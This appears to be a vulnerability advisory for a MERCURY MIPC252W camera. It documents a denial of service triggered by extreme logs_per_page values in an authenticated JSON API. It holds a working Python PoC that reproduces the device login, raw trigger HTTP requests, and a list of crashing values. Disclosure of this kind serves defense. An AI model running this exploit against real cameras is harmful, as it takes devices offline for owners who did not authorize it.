# MERCURY MIPC252W - Denial of Service via Extreme logs_per_page Value

### Information

Vendor: MERCURY

Affected Product: MIPC252W network camera

Affected Firmware Version: 1.0.5 Build 230306 Rel.79931n

Vendor Homepage: https://www.mercurycom.com.cn/

Vendor Contact Information: Technical Support: fae@mercurycom.com.cn; Customer Service: service@mercurycom.com.cn; Hotline: 400-8810-500 (https://www.mercurycom.com.cn/about.html#contact)

![Vendor contact information](images/00_vendor_contact.png)

Affected Component: Authenticated HTTP JSON API service (TCP/80), POST /stok=<token>/ds

### Description

MERCURY MIPC252W network camera firmware 1.0.5 Build 230306 Rel.79931n contains an improper input validation vulnerability in the authenticated HTTP JSON API service. Improper handling of extreme values supplied to the logs_per_page parameter in log retrieval requests disrupts the HTTP service and renders the camera unreachable. An authenticated attacker with access to the web management interface can exploit this issue to cause a denial of service requiring recovery.

### Exploit Demo

**Prerequisites**
- Target: MERCURY MIPC252W network camera, firmware 1.0.5 Build 230306 Rel.79931n, with the web management service reachable on TCP/80.
- Valid web-management credentials for the camera.
- A power-cycle method to restore the camera after each trigger; the device did not recover without a power cycle during confirmation.

**Device identification**

![MERCURY MIPC252W device label](images/01_device_label.jpg)

The device label identifies the MERCURY MIPC252W network camera; serial numbers and QR-code data are pixelated.

![MERCURY MIPC252W firmware version](images/02_firmware_version.png)

The camera management interface reports firmware version 1.0.5 Build 230306 Rel.79931n.

**Confirmed trigger surface**

| # | Trigger point | Confirmed values | Confirmed impact |
|---|---|---|---|
| 1 | `POST /stok=<token>/ds` JSON request, `system.read_logs.logs_per_page` | 16 distinct extreme integer values: `2147483647`, `-1`, `-50`, `-2147483609`, `999999999`, `-114`, `-2147483614`, `-2147483615`, `1175625260`, `151101604`, `173868199`, `2147483598`, `2147483641`, `2147483645`, `356220612`, `493881287` | The camera closes the HTTP connection without a response, stops answering HTTP and ICMP, and requires a power cycle to restore service. |

The issue was identified during authenticated HTTP fuzzing of the log retrieval API. All listed values were confirmed by controlled replay and manual reproduction; the representative value `2147483647` was reproduced in four independent clean runs (three controlled replays and one post-audit recheck).

**Screenshot evidence map:** Variant 1 (extreme `system.read_logs.logs_per_page` values) → [03_poc_terminal_case1.png](images/03_poc_terminal_case1.png), [04_device_state_ping_case1.png](images/04_device_state_ping_case1.png).

**Reproduction procedure**
1. Request `GET /pc/Content.htm` to obtain the RSA public key and challenge nonce, then authenticate with `POST /` as shown in the MSG section.
2. Send a normal `read_logs` request with `logs_per_page` set to the baseline value `50` and confirm HTTP 200.
3. Send the trigger request with `system.read_logs.logs_per_page` set to `2147483647` (see MSG and PoC).
4. Observe that the connection closes without an HTTP response and that `GET /pc/Content.htm` fails.
5. Power-cycle the camera to restore service.

**Verification and controls**
- Representative trigger: `2147483647` reproduced in 4/4 independent runs. In every run the request ended with a connection error without an HTTP response, and the camera remained unreachable at the post-trigger health checks.
- Other confirmed values: all 16 distinct `logs_per_page` values reproduced the same connection close and unreachable state; each required a power cycle to recover.
- Negative controls: all 8 `start_time` values and all 7 `end_time` values returned HTTP 200 and left the camera healthy. The value `2147483647` in `page_num` produced one transient ping delay while the HTTP challenge remained valid; two repeat runs were normal, and the other four values were normal.
- Attribution: every trigger changed only `system.read_logs.logs_per_page` relative to the baseline request. Nine multi-field requests that caused the outage all contained an extreme `logs_per_page` value; after resetting `logs_per_page` to `50`, no request caused loss of availability (one showed the same transient ping delay while HTTP remained reachable). No dependency on other log-query fields was observed.

**Manual reproduction evidence**

The captures and output excerpts below are from the actual human-run reproduction documented for this report; no screenshot or log content is synthesized. Local shell paths, private addresses, and session tokens are redacted.

**Variant 1 — Extreme `system.read_logs.logs_per_page` value**

Observed terminal output (excerpt from the manual reproduction record):
```text
[1/4] Logging in to the camera...
[2/4] Sending normal baseline read_logs request...
[2/4] Baseline: HTTP 200, 47 bytes
[3/4] >>> TRIGGER: POST /stok=<STOK>/ds with logs_per_page=2147483647 (body 139 bytes) <<<
[3/4] Trigger ended with ConnectionError
[4/4] Health check at +1 s: unreachable
[4/4] Health check at +5 s: unreachable
[4/4] Health check at +10 s: unreachable
[4/4] Health check at +16 s: unreachable
```

![Manual PoC terminal output for the logs_per_page trigger](images/03_poc_terminal_case1.png)

*Manual PoC terminal output showing the authenticated baseline request (HTTP 200, 47 bytes), the trigger request with `logs_per_page=2147483647`, the resulting `ConnectionError`, and failed health checks at +1, +5, +10, and +16 seconds.*

![Independent ping check after the trigger](images/04_device_state_ping_case1.png)

*Independent ICMP check during the outage: the camera replies briefly and then returns `Destination Host Unreachable` with 83.33% packet loss; private addresses and the local shell prompt are redacted.*

### POC

The following standalone Python 3 PoC reproduces the representative trigger. It requires `requests` and `cryptography`. Replace the placeholder target address and credentials at the top of the script before execution.

```python
#!/usr/bin/env python3
"""MERCURY MIPC252W logs_per_page denial-of-service PoC.

Authorized testing only. Replace the placeholder connection values below.
"""
import base64
import json
import time
import urllib.parse

import requests
from cryptography.hazmat.primitives.asymmetric import padding, rsa

TARGET_IP = "192.0.2.10"  # replace with the authorized camera IP
TARGET_PORT = 80
USERNAME = "<USERNAME>"  # replace with the web-management username
PASSWORD = "<PASSWORD>"  # replace with the web-management password
REQUEST_INTERVAL = 1.0
TRIGGER_TIMEOUT = 25.0

SECURITY_KEY = "RDpbLfCPsJZ7fiv"
SECURITY_TABLE = (
    "yLwVl0zKqws7LgKPRQ84Mdt708T1qQ3Ha7xv3H7NyU84p21BriUWBU43odz3iP4rBL3cD02KZciXTysVXiV8ngg6vL48rPJyAUw0HurW20xqxv9aYb4M9wK1Ae0wlro510qXeU07kV57fQMc8L6aLgMLwygtc0F10a0Dg70TOoouyFhdysuRMO51yY5ZlOZZLEal1h0t9YQW0Ko7oBwmCAHoic4HYbUyVeU3sfQ1xtXcPcf1aT303wAQhv66qzW"
)

HEADERS = {
    "X-Requested-With": "XMLHttpRequest",
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
    "Accept": "application/json, text/javascript, */*; q=0.01",
    "Content-Type": "application/json; charset=UTF-8",
}

BASELINE_BODY = '{"system":{"read_logs":{"start_time":1796785917,"end_time":1797390717,"page_num":1,"logs_per_page":50,"type":"all"}},"method":"do"}'
TRIGGER_BODY = '{"system":{"read_logs":{"start_time":1796785917,"end_time":1797390717,"page_num":1,"logs_per_page":2147483647,"type":"all"}},"method":"do"}'


def _org_auth_pwd(password):
    a = password
    b = SECURITY_KEY
    d = SECURITY_TABLE
    out = []
    g, f, h = len(a), len(b), len(d)
    e = max(g, f)
    for m in range(e):
        k = l = 187
        if m >= g:
            l = ord(b[m])
        elif m >= f:
            k = ord(a[m])
        else:
            k = ord(a[m])
            l = ord(b[m])
        out.append(d[(k ^ l) % h])
    return "".join(out)


def _parse_rsa_public_key(der):
    for off in range(len(der) - 4):
        if der[off] != 0x30 or der[off + 1] >= len(der) - off - 1:
            continue
        try:
            content = der[off + 2:off + 2 + der[off + 1]]
            i = 0
            vals = []
            for _ in range(2):
                if content[i] != 0x02:
                    raise ValueError
                ln = content[i + 1]
                i += 2
                vals.append(int.from_bytes(content[i:i + ln], "big"))
                i += ln
            if len(vals) == 2 and vals[1] in (3, 65537) and vals[0].bit_length() > 256:
                return rsa.RSAPublicNumbers(vals[1], vals[0]).public_key()
        except Exception:
            continue
    raise ValueError("Unable to parse device RSA public key")


def login(session):
    challenge = session.get(f"http://{TARGET_IP}:{TARGET_PORT}/pc/Content.htm", timeout=5)
    data = challenge.json().get("data", {})
    key_b64 = urllib.parse.unquote(data["key"])
    nonce = str(data["nonce"])
    public_key = _parse_rsa_public_key(base64.b64decode(key_b64))
    plaintext = f"{_org_auth_pwd(PASSWORD)}:{nonce}".encode("utf-8")
    ciphertext = public_key.encrypt(plaintext, padding.PKCS1v15())
    password_field = urllib.parse.quote(base64.b64encode(ciphertext).decode("ascii"), safe="")
    body = {
        "method": "do",
        "login": {"username": USERNAME, "password": password_field, "encrypt_type": "2"},
    }
    response = session.post(
        f"http://{TARGET_IP}:{TARGET_PORT}/",
        data=json.dumps(body, separators=(",", ":")),
        headers={"Content-Type": "application/json; charset=UTF-8"},
        timeout=5,
    )
    payload = response.json()
    if payload.get("error_code") not in (0, None):
        raise RuntimeError(f"login rejected: error_code={payload.get('error_code')}")
    return urllib.parse.unquote(str(payload["stok"]))


def health_check():
    try:
        response = requests.get(f"http://{TARGET_IP}:{TARGET_PORT}/pc/Content.htm", timeout=2)
        data = response.json().get("data", {})
        return bool(data.get("key") and "nonce" in data)
    except (requests.RequestException, ValueError, AttributeError):
        return False


def main():
    session = requests.Session()
    print("[1/4] Logging in to the camera...")
    stok = login(session)
    url = f"http://{TARGET_IP}:{TARGET_PORT}/stok={stok}/ds"

    print("[2/4] Sending normal baseline read_logs request...")
    baseline = session.post(url, headers=HEADERS, data=BASELINE_BODY, timeout=(3.05, 8))
    print(f"[2/4] Baseline: HTTP {baseline.status_code}, {len(baseline.content)} bytes")
    time.sleep(REQUEST_INTERVAL)

    print(f"[3/4] >>> TRIGGER: POST /stok=<STOK>/ds with logs_per_page=2147483647 (body {len(TRIGGER_BODY.encode('utf-8'))} bytes) <<<")
    start = time.time()
    try:
        response = session.post(url, headers=HEADERS, data=TRIGGER_BODY, timeout=(3.05, TRIGGER_TIMEOUT))
        print(f"[3/4] Trigger returned HTTP {response.status_code} after {time.time() - start:.2f} s")
    except requests.RequestException as exc:
        print(f"[3/4] Trigger ended with {type(exc).__name__} after {time.time() - start:.2f} s")

    health_start = time.time()
    for delay in (1, 5, 10, 16):
        wait = delay - (time.time() - health_start)
        if wait > 0:
            time.sleep(wait)
        reachable = health_check()
        print(f"[4/4] Health check at +{delay} s: {'reachable' if reachable else 'unreachable'}")


if __name__ == "__main__":
    main()
```

### MSG

The placeholder sequences `<STOK>`, `<NONCE>`, `<USERNAME>`, `<PASSWORD>`, and `<TARGET_IP>` replace dynamic or private values.

Precondition 1 - obtain the RSA public key and nonce (not the trigger):
```http
GET /pc/Content.htm HTTP/1.1
Host: <TARGET_IP>
Connection: close

```
The HTTP 401 JSON response contains `data.key` (Base64 DER RSA public key) and `data.nonce`.

Precondition 2 - authenticate and obtain a session token (not the trigger):
```http
POST / HTTP/1.1
Host: <TARGET_IP>
Content-Type: application/json; charset=UTF-8
Content-Length: <LENGTH>

{"method":"do","login":{"username":"<USERNAME>","password":"<URL_ENCODED_BASE64(RSA_PKCS1_V1_5(ORG_AUTH_PWD(PASSWORD)+":"+NONCE))>","encrypt_type":"2"}}
```
The `password` value follows the device web UI login flow: apply the `orgAuthPwd` transformation to the password, append `:` and the challenge nonce, encrypt with the device RSA public key using PKCS#1 v1.5, Base64-encode, and URL-encode; `encrypt_type` is `2`. The response is HTTP 200 JSON containing `stok=<STOK>`.

Precondition 3 - verify the normal baseline (not the trigger):
```http
POST /stok=<STOK>/ds HTTP/1.1
Host: <TARGET_IP>
Connection: keep-alive
Content-Length: 131
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: application/json, text/javascript, */*; q=0.01
Content-Type: application/json; charset=UTF-8
Referer: http://<TARGET_IP>/
Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7

{"system":{"read_logs":{"start_time":1796785917,"end_time":1797390717,"page_num":1,"logs_per_page":50,"type":"all"}},"method":"do"}
```

>>> TRIGGER REQUEST <<<
```http
POST /stok=<STOK>/ds HTTP/1.1
Host: <TARGET_IP>
Connection: keep-alive
Content-Length: 139
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: application/json, text/javascript, */*; q=0.01
Content-Type: application/json; charset=UTF-8
Referer: http://<TARGET_IP>/
Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7

{"system":{"read_logs":{"start_time":1796785917,"end_time":1797390717,"page_num":1,"logs_per_page":2147483647,"type":"all"}},"method":"do"}
```
The exact trigger JSON body byte length is 139 bytes; angle-bracket placeholders denote values described above. No post-trigger HTTP request is required; availability checks use `GET /pc/Content.htm` after the trigger.

### Credit

```text
CRFuzzer
```
